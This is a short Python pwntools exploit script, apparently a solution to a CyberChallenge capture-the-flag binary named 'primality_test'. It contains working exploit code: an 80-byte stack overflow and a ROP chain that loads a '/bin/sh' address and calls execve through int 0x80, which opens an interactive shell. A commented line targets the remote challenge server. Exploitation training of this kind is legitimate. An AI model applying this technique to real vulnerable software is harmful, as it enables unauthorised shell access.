#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template primality_test
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'primality_test')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak *0x{exe.entry:x}
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     i386-32-little
# RELRO:      Partial RELRO
# Stack:      No canary found
# NX:         NX enabled
# PIE:        No PIE (0x8048000)

'''
0x08048606 : pop eax ; int 0x80
0x08048873 : pop ebp ; cld ; leave ; ret
0x08048603 : pop ebp ; jmp 0x8048590
0x080488f7 : pop ebp ; lea esp, [ecx - 4] ; ret
0x0804872b : pop ebp ; ret
0x080488f6 : pop ebx ; pop ebp ; lea esp, [ecx - 4] ; ret
0x08048609 : pop ebx ; pop ecx ; ret
0x08048958 : pop ebx ; pop esi ; pop edi ; pop ebp ; ret
0x08048435 : pop ebx ; ret
'''


offset = 80

main = 0x8048877

popeax_int80 = 0x08048606
popebx =0x08048435


binshLibc = 0xf7f30140

binsh_insideBinary = 0x8049991

# Provo a vedere se riesco a tornare al main

# Funziona
# payload = flat(
#     b'A'*64,
#     b'A'*16,
#     main
# )

# Funziona
# payload = flat(
#     b'A'*offset,
#     main
# )

# io = remote("rop.challs.cyberchallenge.it", 9130)
io = start()


payload = flat(
    b"A"*offset,
    popebx, binsh_insideBinary,
    popeax_int80, 0x0b,
)


print(io.recvuntil(b"Enter a number: "))

io.sendline(payload)

io.interactive()

